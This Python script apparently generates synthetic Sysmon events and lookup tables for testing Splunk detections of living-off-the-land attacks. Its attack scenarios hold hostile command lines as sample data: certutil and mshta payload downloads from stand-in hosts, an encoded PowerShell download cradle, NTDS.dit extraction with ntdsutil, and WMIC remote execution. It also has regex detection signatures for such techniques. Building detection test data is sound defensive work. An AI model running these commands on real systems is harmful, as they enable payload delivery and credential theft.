#!/usr/bin/env python3
"""
LOTL Detection POC Data Generator
Generates realistic Sysmon events and lookup tables for Splunk
"""

import json
import csv
import random
from datetime import datetime, timedelta
import os

# Load environment
with open('environment.json', 'r') as f:
    ENV = json.load(f)

# Configuration
START_DATE = datetime(2025, 11, 24, 0, 0, 0)  # 7 days ago from Nov 30
END_DATE = datetime(2025, 11, 30, 23, 59, 59)
OUTPUT_DIR = 'output'

os.makedirs(OUTPUT_DIR, exist_ok=True)

# ============================================================================
# LOOKUP TABLE GENERATORS
# ============================================================================

def generate_assets_lookup():
    """Generate assets.csv lookup table"""
    rows = []
    
    for dc in ENV['assets']['domain_controllers']:
        rows.append({
            'hostname': dc['hostname'],
            'ip': dc['ip'],
            'os': dc['os'],
            'criticality': dc['criticality'],
            'role': dc['role'],
            'is_domain_controller': 'true',
            'department': 'IT',
            'risk_modifier': '2.0'
        })
    
    for srv in ENV['assets']['servers']:
        rows.append({
            'hostname': srv['hostname'],
            'ip': srv['ip'],
            'os': srv['os'],
            'criticality': srv['criticality'],
            'role': srv['role'],
            'is_domain_controller': 'false',
            'department': 'IT',
            'risk_modifier': '1.5'
        })
    
    for ws in ENV['assets']['workstations']:
        modifier = '1.2' if ws['criticality'] == 'high' else '1.0'
        rows.append({
            'hostname': ws['hostname'],
            'ip': ws['ip'],
            'os': ws['os'],
            'criticality': ws['criticality'],
            'role': ws['role'],
            'is_domain_controller': 'false',
            'department': ws['department'],
            'risk_modifier': modifier
        })
    
    with open(f'{OUTPUT_DIR}/assets.csv', 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=['hostname', 'ip', 'os', 'criticality', 'role', 'is_domain_controller', 'department', 'risk_modifier'])
        writer.writeheader()
        writer.writerows(rows)
    
    print(f"Generated assets.csv with {len(rows)} entries")


def generate_identities_lookup():
    """Generate identities.csv lookup table"""
    rows = []
    
    all_users = (
        ENV['users']['domain_admins'] + 
        ENV['users']['local_admins'] + 
        ENV['users']['service_accounts'] + 
        ENV['users']['standard_users']
    )
    
    for user in all_users:
        risk_mod = {
            'domain_admin': '0.5',
            'local_admin': '0.3',
            'service_account': '0.4',
            'standard': '0.0'
        }.get(user['privilege'], '0.0')
        
        rows.append({
            'username': user['username'],
            'full_name': user['full_name'],
            'department': user['department'],
            'privilege': user['privilege'],
            'account_age_days': user['account_age_days'],
            'is_service_account': str(user['is_service_account']).lower(),
            'is_new_account': 'true' if user['account_age_days'] < 30 else 'false',
            'primary_host': user['primary_host'],
            'risk_modifier': risk_mod
        })
    
    with open(f'{OUTPUT_DIR}/identities.csv', 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=['username', 'full_name', 'department', 'privilege', 'account_age_days', 'is_service_account', 'is_new_account', 'primary_host', 'risk_modifier'])
        writer.writeheader()
        writer.writerows(rows)
    
    print(f"Generated identities.csv with {len(rows)} entries")


def generate_lolbins_lookup():
    """Generate lolbins.csv lookup table"""
    lolbins = [
        # High-risk downloaders
        {'binary_name': 'certutil.exe', 'category': 'download', 'risk_base': '30', 'is_lolbin': 'true', 'legitimate_use': 'Certificate management'},
        {'binary_name': 'bitsadmin.exe', 'category': 'download', 'risk_base': '30', 'is_lolbin': 'true', 'legitimate_use': 'Background transfers'},
        {'binary_name': 'curl.exe', 'category': 'download', 'risk_base': '20', 'is_lolbin': 'true', 'legitimate_use': 'HTTP requests'},
        
        # Execution/Proxy
        {'binary_name': 'rundll32.exe', 'category': 'execution', 'risk_base': '25', 'is_lolbin': 'true', 'legitimate_use': 'DLL execution'},
        {'binary_name': 'regsvr32.exe', 'category': 'execution', 'risk_base': '30', 'is_lolbin': 'true', 'legitimate_use': 'COM registration'},
        {'binary_name': 'mshta.exe', 'category': 'execution', 'risk_base': '35', 'is_lolbin': 'true', 'legitimate_use': 'HTA execution'},
        {'binary_name': 'msbuild.exe', 'category': 'execution', 'risk_base': '30', 'is_lolbin': 'true', 'legitimate_use': 'Build projects'},
        {'binary_name': 'installutil.exe', 'category': 'execution', 'risk_base': '30', 'is_lolbin': 'true', 'legitimate_use': '.NET installer'},
        
        # Scripting
        {'binary_name': 'powershell.exe', 'category': 'scripting', 'risk_base': '15', 'is_lolbin': 'true', 'legitimate_use': 'Administration'},
        {'binary_name': 'pwsh.exe', 'category': 'scripting', 'risk_base': '15', 'is_lolbin': 'true', 'legitimate_use': 'PowerShell Core'},
        {'binary_name': 'cmd.exe', 'category': 'scripting', 'risk_base': '10', 'is_lolbin': 'true', 'legitimate_use': 'Command prompt'},
        {'binary_name': 'wscript.exe', 'category': 'scripting', 'risk_base': '25', 'is_lolbin': 'true', 'legitimate_use': 'VBScript/JScript'},
        {'binary_name': 'cscript.exe', 'category': 'scripting', 'risk_base': '25', 'is_lolbin': 'true', 'legitimate_use': 'VBScript/JScript'},
        
        # Discovery/Recon
        {'binary_name': 'wmic.exe', 'category': 'discovery', 'risk_base': '20', 'is_lolbin': 'true', 'legitimate_use': 'WMI queries'},
        {'binary_name': 'whoami.exe', 'category': 'discovery', 'risk_base': '10', 'is_lolbin': 'true', 'legitimate_use': 'User info'},
        {'binary_name': 'net.exe', 'category': 'discovery', 'risk_base': '15', 'is_lolbin': 'true', 'legitimate_use': 'Network commands'},
        {'binary_name': 'nltest.exe', 'category': 'discovery', 'risk_base': '25', 'is_lolbin': 'true', 'legitimate_use': 'Domain queries'},
        
        # Credential access
        {'binary_name': 'ntdsutil.exe', 'category': 'credential_access', 'risk_base': '50', 'is_lolbin': 'true', 'legitimate_use': 'AD maintenance'},
        
        # Lateral movement
        {'binary_name': 'psexec.exe', 'category': 'lateral_movement', 'risk_base': '35', 'is_lolbin': 'true', 'legitimate_use': 'Remote execution'},
        
        # Defense evasion
        {'binary_name': 'netsh.exe', 'category': 'defense_evasion', 'risk_base': '20', 'is_lolbin': 'true', 'legitimate_use': 'Network config'},
    ]
    
    with open(f'{OUTPUT_DIR}/lolbins.csv', 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=['binary_name', 'category', 'risk_base', 'is_lolbin', 'legitimate_use'])
        writer.writeheader()
        writer.writerows(lolbins)
    
    print(f"Generated lolbins.csv with {len(lolbins)} entries")


def generate_parent_child_lookup():
    """Generate parent_child_anomalies.csv lookup table"""
    anomalies = [
        # Office spawning shells - ALWAYS BAD
        {'parent_name': 'WINWORD.EXE', 'child_name': 'cmd.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'Word spawning command prompt'},
        {'parent_name': 'WINWORD.EXE', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'Word spawning PowerShell'},
        {'parent_name': 'WINWORD.EXE', 'child_name': 'wscript.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'Word spawning WScript'},
        {'parent_name': 'WINWORD.EXE', 'child_name': 'mshta.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'Word spawning MSHTA'},
        {'parent_name': 'EXCEL.EXE', 'child_name': 'cmd.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'Excel spawning command prompt'},
        {'parent_name': 'EXCEL.EXE', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'Excel spawning PowerShell'},
        {'parent_name': 'POWERPNT.EXE', 'child_name': 'cmd.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'PowerPoint spawning command prompt'},
        {'parent_name': 'POWERPNT.EXE', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'PowerPoint spawning PowerShell'},
        {'parent_name': 'OUTLOOK.EXE', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '50', 'description': 'Outlook spawning PowerShell'},
        
        # Browser spawning LOLBins
        {'parent_name': 'chrome.exe', 'child_name': 'rundll32.exe', 'is_anomaly': 'true', 'risk_score': '45', 'description': 'Chrome spawning rundll32'},
        {'parent_name': 'chrome.exe', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '45', 'description': 'Chrome spawning PowerShell'},
        {'parent_name': 'msedge.exe', 'child_name': 'rundll32.exe', 'is_anomaly': 'true', 'risk_score': '45', 'description': 'Edge spawning rundll32'},
        {'parent_name': 'firefox.exe', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '45', 'description': 'Firefox spawning PowerShell'},
        
        # Svchost spawning interactive shells
        {'parent_name': 'svchost.exe', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '40', 'description': 'Service spawning PowerShell'},
        {'parent_name': 'svchost.exe', 'child_name': 'cmd.exe', 'is_anomaly': 'true', 'risk_score': '40', 'description': 'Service spawning cmd'},
        
        # WMI spawning shells (lateral movement indicator)
        {'parent_name': 'wmiprvse.exe', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '45', 'description': 'WMI spawning PowerShell'},
        {'parent_name': 'wmiprvse.exe', 'child_name': 'cmd.exe', 'is_anomaly': 'true', 'risk_score': '45', 'description': 'WMI spawning cmd'},
        
        # Unusual execution proxies
        {'parent_name': 'mshta.exe', 'child_name': 'powershell.exe', 'is_anomaly': 'true', 'risk_score': '45', 'description': 'MSHTA spawning PowerShell'},
        {'parent_name': 'regsvr32.exe', 'child_name': 'cmd.exe', 'is_anomaly': 'true', 'risk_score': '45', 'description': 'Regsvr32 spawning cmd'},
    ]
    
    with open(f'{OUTPUT_DIR}/parent_child_anomalies.csv', 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=['parent_name', 'child_name', 'is_anomaly', 'risk_score', 'description'])
        writer.writeheader()
        writer.writerows(anomalies)
    
    print(f"Generated parent_child_anomalies.csv with {len(anomalies)} entries")


def generate_signatures_lookup():
    """Generate high_fidelity_signatures.csv lookup table"""
    signatures = [
        # Certutil abuse
        {'pattern': 'certutil.*-urlcache', 'risk_score': '60', 'mitre_id': 'T1105', 'description': 'Certutil downloading file', 'is_regex': 'true'},
        {'pattern': 'certutil.*-verifyctl', 'risk_score': '60', 'mitre_id': 'T1105', 'description': 'Certutil downloading via verifyctl', 'is_regex': 'true'},
        {'pattern': 'certutil.*-decode', 'risk_score': '40', 'mitre_id': 'T1140', 'description': 'Certutil decoding file', 'is_regex': 'true'},
        
        # PowerShell encoded commands
        {'pattern': 'powershell.*-enc', 'risk_score': '45', 'mitre_id': 'T1059.001', 'description': 'PowerShell encoded command', 'is_regex': 'true'},
        {'pattern': 'powershell.*-encodedcommand', 'risk_score': '45', 'mitre_id': 'T1059.001', 'description': 'PowerShell encoded command', 'is_regex': 'true'},
        {'pattern': 'powershell.*downloadstring', 'risk_score': '55', 'mitre_id': 'T1059.001', 'description': 'PowerShell download cradle', 'is_regex': 'true'},
        {'pattern': 'powershell.*-nop.*-w hidden', 'risk_score': '50', 'mitre_id': 'T1059.001', 'description': 'PowerShell hidden window', 'is_regex': 'true'},
        {'pattern': 'powershell.*iex', 'risk_score': '45', 'mitre_id': 'T1059.001', 'description': 'PowerShell invoke expression', 'is_regex': 'true'},
        
        # NTDS.dit extraction (Volt Typhoon)
        {'pattern': 'ntdsutil.*ifm', 'risk_score': '80', 'mitre_id': 'T1003.003', 'description': 'NTDS.dit extraction via IFM', 'is_regex': 'true'},
        {'pattern': 'ntdsutil.*snapshot', 'risk_score': '70', 'mitre_id': 'T1003.003', 'description': 'NTDS.dit snapshot creation', 'is_regex': 'true'},
        {'pattern': 'ntdsutil.*"activate instance ntds"', 'risk_score': '75', 'mitre_id': 'T1003.003', 'description': 'NTDS.dit instance activation', 'is_regex': 'true'},
        
        # Netsh port forwarding (Volt Typhoon)
        {'pattern': 'netsh.*portproxy.*add', 'risk_score': '55', 'mitre_id': 'T1090', 'description': 'Netsh port forwarding', 'is_regex': 'true'},
        {'pattern': 'netsh.*advfirewall.*firewall.*add', 'risk_score': '40', 'mitre_id': 'T1562.004', 'description': 'Firewall rule addition', 'is_regex': 'true'},
        
        # Log clearing
        {'pattern': 'wevtutil.*cl.*security', 'risk_score': '65', 'mitre_id': 'T1070.001', 'description': 'Security log clearing', 'is_regex': 'true'},
        {'pattern': 'wevtutil.*cl.*system', 'risk_score': '55', 'mitre_id': 'T1070.001', 'description': 'System log clearing', 'is_regex': 'true'},
        
        # MSHTA abuse
        {'pattern': 'mshta.*http', 'risk_score': '60', 'mitre_id': 'T1218.005', 'description': 'MSHTA loading remote content', 'is_regex': 'true'},
        {'pattern': 'mshta.*javascript', 'risk_score': '55', 'mitre_id': 'T1218.005', 'description': 'MSHTA executing JavaScript', 'is_regex': 'true'},
        {'pattern': 'mshta.*vbscript', 'risk_score': '55', 'mitre_id': 'T1218.005', 'description': 'MSHTA executing VBScript', 'is_regex': 'true'},
        
        # Regsvr32 abuse (Squiblydoo)
        {'pattern': 'regsvr32.*/s.*/n.*/u.*/i:', 'risk_score': '65', 'mitre_id': 'T1218.010', 'description': 'Regsvr32 Squiblydoo attack', 'is_regex': 'true'},
        {'pattern': 'regsvr32.*scrobj', 'risk_score': '65', 'mitre_id': 'T1218.010', 'description': 'Regsvr32 loading scrobj.dll', 'is_regex': 'true'},
        
        # WMIC lateral movement
        {'pattern': 'wmic.*/node:', 'risk_score': '45', 'mitre_id': 'T1047', 'description': 'WMIC remote execution', 'is_regex': 'true'},
        {'pattern': 'wmic.*process.*call.*create', 'risk_score': '50', 'mitre_id': 'T1047', 'description': 'WMIC process creation', 'is_regex': 'true'},
        
        # Bitsadmin abuse
        {'pattern': 'bitsadmin.*/transfer', 'risk_score': '50', 'mitre_id': 'T1197', 'description': 'Bitsadmin file transfer', 'is_regex': 'true'},
        {'pattern': 'bitsadmin.*/create.*/addfile', 'risk_score': '50', 'mitre_id': 'T1197', 'description': 'Bitsadmin job creation', 'is_regex': 'true'},
    ]
    
    with open(f'{OUTPUT_DIR}/high_fidelity_signatures.csv', 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=['pattern', 'risk_score', 'mitre_id', 'description', 'is_regex'])
        writer.writeheader()
        writer.writerows(signatures)
    
    print(f"Generated high_fidelity_signatures.csv with {len(signatures)} entries")


# ============================================================================
# SYSMON EVENT GENERATOR
# ============================================================================

def get_all_hosts():
    """Get flat list of all hostnames"""
    hosts = []
    hosts.extend([h['hostname'] for h in ENV['assets']['domain_controllers']])
    hosts.extend([h['hostname'] for h in ENV['assets']['servers']])
    hosts.extend([h['hostname'] for h in ENV['assets']['workstations']])
    return hosts


def get_all_users():
    """Get flat list of all users with their details"""
    users = []
    for category in ['domain_admins', 'local_admins', 'service_accounts', 'standard_users']:
        users.extend(ENV['users'][category])
    return users


def get_user_by_host(hostname):
    """Get likely user for a given host"""
    for category in ['domain_admins', 'local_admins', 'service_accounts', 'standard_users']:
        for user in ENV['users'][category]:
            if user.get('primary_host') == hostname:
                return user
    return random.choice(get_all_users())


def random_timestamp(day_offset=0):
    """Generate random timestamp for a given day"""
    base = START_DATE + timedelta(days=day_offset)
    hour = random.randint(0, 23)
    minute = random.randint(0, 59)
    second = random.randint(0, 59)
    return base.replace(hour=hour, minute=minute, second=second)


def business_hours_timestamp(day_offset=0):
    """Generate timestamp during business hours"""
    base = START_DATE + timedelta(days=day_offset)
    hour = random.randint(8, 17)
    minute = random.randint(0, 59)
    second = random.randint(0, 59)
    return base.replace(hour=hour, minute=minute, second=second)


def off_hours_timestamp(day_offset=0):
    """Generate timestamp outside business hours"""
    base = START_DATE + timedelta(days=day_offset)
    hour = random.choice([0, 1, 2, 3, 4, 5, 6, 7, 20, 21, 22, 23])
    minute = random.randint(0, 59)
    second = random.randint(0, 59)
    return base.replace(hour=hour, minute=minute, second=second)


def create_sysmon_event(timestamp, host, user, parent_image, parent_cmd, image, cmd, original_filename=None):
    """Create a Sysmon-like event dictionary"""
    if original_filename is None:
        original_filename = image.split('\\')[-1]
    
    return {
        '_time': timestamp.strftime('%Y-%m-%dT%H:%M:%S'),
        'EventCode': '1',
        'host': host,
        'User': user,
        'ParentImage': parent_image,
        'ParentCommandLine': parent_cmd,
        'Image': image,
        'CommandLine': cmd,
        'OriginalFileName': original_filename,
        'ProcessId': str(random.randint(1000, 65000)),
        'ParentProcessId': str(random.randint(1000, 65000)),
        'IntegrityLevel': random.choice(['Medium', 'High', 'System']),
        'CurrentDirectory': f'C:\\Users\\{user}\\' if 'standard' in user or 'user.' in user else 'C:\\Windows\\System32\\'
    }


def generate_normal_activity():
    """Generate normal, benign activity across all hosts"""
    events = []
    
    # Common legitimate processes
    normal_processes = [
        ('C:\\Windows\\explorer.exe', 'C:\\Windows\\explorer.exe', 'C:\\Windows\\System32\\cmd.exe', 'cmd.exe /c dir'),
        ('C:\\Windows\\System32\\services.exe', 'C:\\Windows\\System32\\services.exe', 'C:\\Windows\\System32\\svchost.exe', 'svchost.exe -k netsvcs'),
        ('C:\\Windows\\System32\\cmd.exe', 'cmd.exe', 'C:\\Windows\\System32\\ping.exe', 'ping localhost'),
        ('C:\\Windows\\explorer.exe', 'C:\\Windows\\explorer.exe', 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', 'WINWORD.EXE'),
        ('C:\\Windows\\explorer.exe', 'C:\\Windows\\explorer.exe', 'C:\\Program Files\\Google\\Chrome\\chrome.exe', 'chrome.exe'),
        ('C:\\Windows\\System32\\taskeng.exe', 'taskeng.exe', 'C:\\Windows\\System32\\cmd.exe', 'cmd.exe /c echo test'),
    ]
    
    # Generate events for each day
    for day in range(7):
        for host in get_all_hosts():
            user = get_user_by_host(host)
            
            # 10-30 normal events per host per day
            num_events = random.randint(10, 30)
            
            for _ in range(num_events):
                parent_image, parent_cmd, image, cmd = random.choice(normal_processes)
                ts = business_hours_timestamp(day)
                
                events.append(create_sysmon_event(
                    ts, host, user['username'],
                    parent_image, parent_cmd, image, cmd
                ))
    
    return events


def generate_legitimate_lolbin_activity():
    """Generate legitimate LOLBin usage (for baseline)"""
    events = []
    
    # IT admins legitimately using PowerShell
    it_users = ENV['users']['domain_admins'] + ENV['users']['local_admins']
    
    for day in range(7):
        for user in it_users:
            # Admins run PowerShell 5-15 times per day
            for _ in range(random.randint(5, 15)):
                ts = business_hours_timestamp(day)
                events.append(create_sysmon_event(
                    ts, user['primary_host'], user['username'],
                    'C:\\Windows\\explorer.exe', 'explorer.exe',
                    'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
                    'powershell.exe -Command Get-Process'
                ))
            
            # Occasional net.exe usage
            for _ in range(random.randint(1, 3)):
                ts = business_hours_timestamp(day)
                events.append(create_sysmon_event(
                    ts, user['primary_host'], user['username'],
                    'C:\\Windows\\System32\\cmd.exe', 'cmd.exe',
                    'C:\\Windows\\System32\\net.exe',
                    'net.exe user'
                ))
    
    # Service accounts running scheduled tasks
    for svc in ENV['users']['service_accounts']:
        for day in range(7):
            # wmic for monitoring
            if svc['username'] == 'svc_monitor':
                for _ in range(random.randint(20, 30)):
                    ts = random_timestamp(day)
                    events.append(create_sysmon_event(
                        ts, 'APP01', svc['username'],
                        'C:\\Windows\\System32\\taskeng.exe', 'taskeng.exe',
                        'C:\\Windows\\System32\\wbem\\wmic.exe',
                        'wmic.exe cpu get loadpercentage'
                    ))
    
    # Engineers occasionally use PowerShell
    eng_users = [u for u in ENV['users']['standard_users'] if u['department'] == 'Engineering']
    for user in eng_users:
        for day in range(7):
            for _ in range(random.randint(0, 3)):
                ts = business_hours_timestamp(day)
                events.append(create_sysmon_event(
                    ts, user['primary_host'], user['username'],
                    'C:\\Windows\\explorer.exe', 'explorer.exe',
                    'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
                    'powershell.exe -Command Get-ChildItem'
                ))
    
    return events


def generate_attack_scenarios():
    """Generate the embedded attack scenarios"""
    events = []
    
    # TP-1: Certutil download on WS005 by standard HR user (Day 5)
    events.append(create_sysmon_event(
        datetime(2025, 11, 29, 14, 32, 15),  # Day 5
        'WS005', 'user.noa',
        'C:\\Windows\\System32\\cmd.exe', 'cmd.exe',
        'C:\\Windows\\System32\\certutil.exe',
        'certutil.exe -urlcache -split -f http://malicious-domain.com/payload.exe C:\\Users\\user.noa\\Downloads\\update.exe'
    ))
    
    # TP-2: Office macro - WINWORD spawning PowerShell (Day 6)
    events.append(create_sysmon_event(
        datetime(2025, 11, 30, 10, 15, 42),  # Day 6
        'WS003', 'user.yael',
        'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', 'WINWORD.EXE /n "Q4_Report.docm"',
        'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
        'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAALwBzAGgAZQBsAGwALgBwAHMAMQAnACkA'
    ))
    
    # TP-3: Renamed binary - powershell renamed to svchost (Day 4)
    events.append(create_sysmon_event(
        datetime(2025, 11, 28, 16, 45, 33),  # Day 4
        'WS008', 'user.eli',
        'C:\\Windows\\explorer.exe', 'explorer.exe',
        'C:\\Users\\user.eli\\AppData\\Local\\Temp\\svchost.exe',
        'svchost.exe -Command "Get-Process | Out-File C:\\temp\\procs.txt"',
        original_filename='powershell.exe'  # PE header reveals true identity
    ))
    
    # TP-4: NTDS.dit extraction on DC01 by admin at 3 AM (Day 6) - Volt Typhoon
    events.append(create_sysmon_event(
        datetime(2025, 11, 30, 3, 22, 8),  # Day 6, 3 AM
        'DC01', 'admin.david',
        'C:\\Windows\\System32\\cmd.exe', 'cmd.exe',
        'C:\\Windows\\System32\\ntdsutil.exe',
        'ntdsutil.exe "activate instance ntds" ifm "create full C:\\temp\\ntds_backup" quit quit'
    ))
    
    # TP-5: WMIC lateral movement to DC02 at 2 AM (Day 5)
    events.append(create_sysmon_event(
        datetime(2025, 11, 29, 2, 14, 55),  # Day 5, 2 AM
        'WS007', 'user.maya',
        'C:\\Windows\\System32\\cmd.exe', 'cmd.exe',
        'C:\\Windows\\System32\\wbem\\wmic.exe',
        'wmic.exe /node:DC02 process call create "powershell.exe -enc BASE64ENCODEDPAYLOAD"'
    ))
    
    # TP-6: Statistical anomaly - HR user runs 50 PowerShell commands (Day 7)
    # user.oren normally runs 0-1 PowerShell per day, today runs 50
    for i in range(50):
        ts = datetime(2025, 11, 30, 11, 30, 0) + timedelta(minutes=i)
        events.append(create_sysmon_event(
            ts,
            'WS006', 'user.oren',
            'C:\\Windows\\System32\\cmd.exe', 'cmd.exe',
            'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
            f'powershell.exe -Command "Get-ADUser -Filter * | Select-Object SamAccountName" #{i}'
        ))
    
    # TP-7: MSHTA with URL on WS012 (Day 4)
    events.append(create_sysmon_event(
        datetime(2025, 11, 28, 9, 20, 17),  # Day 4
        'WS012', 'user.tal',
        'C:\\Windows\\explorer.exe', 'explorer.exe',
        'C:\\Windows\\System32\\mshta.exe',
        'mshta.exe http://evil-site.com/payload.hta'
    ))
    
    # FP-1: Admin running PowerShell on APP01 during change window (Day 3, Thursday 10 PM)
    events.append(create_sysmon_event(
        datetime(2025, 11, 27, 22, 15, 30),  # Day 3, Thursday 10 PM = change window
        'APP01', 'admin.sarah',
        'C:\\Windows\\System32\\cmd.exe', 'cmd.exe',
        'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
        'powershell.exe -Command "Restart-Service AppPool"'
    ))
    
    # FP-2: IT user running certutil -hashfile (legitimate use, Day 2)
    events.append(create_sysmon_event(
        datetime(2025, 11, 26, 14, 0, 22),  # Day 2
        'WS001', 'it.michael',
        'C:\\Windows\\System32\\cmd.exe', 'cmd.exe',
        'C:\\Windows\\System32\\certutil.exe',
        'certutil.exe -hashfile C:\\Downloads\\installer.exe SHA256'
    ))
    
    # FP-3: Service account running scheduled wmic (generated in legitimate activity)
    # Already covered in generate_legitimate_lolbin_activity()
    
    return events


def generate_baseline_stats():
    """Generate baseline statistics lookup based on the generated events"""
    # This would normally be computed from historical data
    # For POC, we pre-compute expected baselines
    
    baselines = []
    
    # IT admins - high PowerShell usage
    for user in ENV['users']['domain_admins'] + ENV['users']['local_admins']:
        baselines.append({
            'username': user['username'],
            'binary_name': 'powershell.exe',
            'avg_daily_exec': '10.0',
            'stdev_daily_exec': '3.0',
            'min_daily_exec': '5',
            'max_daily_exec': '18'
        })
        baselines.append({
            'username': user['username'],
            'binary_name': 'net.exe',
            'avg_daily_exec': '2.0',
            'stdev_daily_exec': '1.0',
            'min_daily_exec': '0',
            'max_daily_exec': '5'
        })
    
    # Service accounts - specific patterns
    baselines.append({
        'username': 'svc_monitor',
        'binary_name': 'wmic.exe',
        'avg_daily_exec': '25.0',
        'stdev_daily_exec': '5.0',
        'min_daily_exec': '20',
        'max_daily_exec': '35'
    })
    
    # Engineers - occasional PowerShell
    for user in [u for u in ENV['users']['standard_users'] if u['department'] == 'Engineering']:
        baselines.append({
            'username': user['username'],
            'binary_name': 'powershell.exe',
            'avg_daily_exec': '1.5',
            'stdev_daily_exec': '1.0',
            'min_daily_exec': '0',
            'max_daily_exec': '4'
        })
    
    # HR users - almost never use PowerShell (important for TP-6)
    for user in [u for u in ENV['users']['standard_users'] if u['department'] == 'HR']:
        baselines.append({
            'username': user['username'],
            'binary_name': 'powershell.exe',
            'avg_daily_exec': '0.1',
            'stdev_daily_exec': '0.3',
            'min_daily_exec': '0',
            'max_daily_exec': '1'
        })
    
    # Standard users - rarely use LOLBins
    for user in ENV['users']['standard_users']:
        baselines.append({
            'username': user['username'],
            'binary_name': 'certutil.exe',
            'avg_daily_exec': '0.0',
            'stdev_daily_exec': '0.0',
            'min_daily_exec': '0',
            'max_daily_exec': '0'
        })
        baselines.append({
            'username': user['username'],
            'binary_name': 'wmic.exe',
            'avg_daily_exec': '0.0',
            'stdev_daily_exec': '0.0',
            'min_daily_exec': '0',
            'max_daily_exec': '0'
        })
    
    with open(f'{OUTPUT_DIR}/baseline_stats.csv', 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=['username', 'binary_name', 'avg_daily_exec', 'stdev_daily_exec', 'min_daily_exec', 'max_daily_exec'])
        writer.writeheader()
        writer.writerows(baselines)
    
    print(f"Generated baseline_stats.csv with {len(baselines)} entries")


def generate_change_windows_lookup():
    """Generate change_windows.csv for time-based detection"""
    windows = [
        {'day_of_week': '4', 'start_hour': '22', 'end_hour': '24', 'description': 'Thursday evening maintenance'},
        {'day_of_week': '5', 'start_hour': '0', 'end_hour': '6', 'description': 'Friday early morning maintenance'},
    ]
    
    with open(f'{OUTPUT_DIR}/change_windows.csv', 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=['day_of_week', 'start_hour', 'end_hour', 'description'])
        writer.writeheader()
        writer.writerows(windows)
    
    print(f"Generated change_windows.csv with {len(windows)} entries")


def main():
    print("=" * 60)
    print("LOTL Detection POC Data Generator")
    print("=" * 60)
    print()
    
    # Generate lookup tables
    print("Generating lookup tables...")
    generate_assets_lookup()
    generate_identities_lookup()
    generate_lolbins_lookup()
    generate_parent_child_lookup()
    generate_signatures_lookup()
    generate_baseline_stats()
    generate_change_windows_lookup()
    
    print()
    print("Generating Sysmon events...")
    
    # Generate events
    all_events = []
    
    normal = generate_normal_activity()
    print(f"  - Normal activity: {len(normal)} events")
    all_events.extend(normal)
    
    legitimate = generate_legitimate_lolbin_activity()
    print(f"  - Legitimate LOLBin usage: {len(legitimate)} events")
    all_events.extend(legitimate)
    
    attacks = generate_attack_scenarios()
    print(f"  - Attack scenarios: {len(attacks)} events")
    all_events.extend(attacks)
    
    # Sort by timestamp
    all_events.sort(key=lambda x: x['_time'])
    
    # Write to CSV
    fieldnames = ['_time', 'EventCode', 'host', 'User', 'ParentImage', 'ParentCommandLine', 
                  'Image', 'CommandLine', 'OriginalFileName', 'ProcessId', 'ParentProcessId',
                  'IntegrityLevel', 'CurrentDirectory']
    
    with open(f'{OUTPUT_DIR}/sysmon_events.csv', 'w', newline='') as f:
        writer = csv.DictWriter(f, fieldnames=fieldnames)
        writer.writeheader()
        writer.writerows(all_events)
    
    print()
    print(f"Total events generated: {len(all_events)}")
    print(f"Output directory: {OUTPUT_DIR}/")
    print()
    print("Files generated:")
    for f in os.listdir(OUTPUT_DIR):
        size = os.path.getsize(f'{OUTPUT_DIR}/{f}')
        print(f"  - {f} ({size:,} bytes)")
    
    print()
    print("=" * 60)
    print("Data generation complete!")
    print("=" * 60)


if __name__ == '__main__':
    main()
